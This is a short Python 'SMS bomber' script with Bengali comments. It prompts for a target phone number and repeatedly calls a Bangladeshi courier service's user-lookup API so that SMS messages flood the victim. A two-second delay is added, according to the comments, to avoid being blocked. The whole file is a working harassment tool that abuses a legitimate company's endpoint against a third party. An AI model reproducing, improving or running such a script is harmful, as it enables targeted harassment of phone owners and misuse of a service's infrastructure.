import requests
import time

# টার্গেট নাম্বার ইনপুট (যেমন: 01906xxxxxx)
target = input("Enter Target Number: ")

# REDX এর জন্য নাম্বার ফরম্যাট ঠিক করা (88 সহ)
if target.startswith("0"):
    redx_target = "88" + target
else:
    redx_target = target

# আপনার খুঁজে পাওয়া এপিআই লিঙ্কটি এখানে সাজানো হয়েছে
api_url = f"https://api.redx.com.bd/v4/redx/does-user-exist?phoneNumber={redx_target}"

print(f"\nStarting Bombing on {target}...\n")

# লুপ চালিয়ে এসএমএস পাঠানো
for i in range(10): # এখানে ১০টি এসএমএস যাবে
    try:
        # REDX এ GET রিকোয়েস্ট পাঠাতে হয়
        response = requests.get(api_url, timeout=10)
        
        if response.status_code == 200:
            print(f"[{i+1}] REDX SMS Sent Successfully!")
        else:
            print(f"[{i+1}] Failed! Status: {response.status_code}")
            
    except Exception as e:
        print(f"Error at SMS {i+1}: Check Internet or API")
    
    # ২ সেকেন্ড বিরতি যাতে ব্লক না করে
    time.sleep(2)

print("\nTask Completed!")
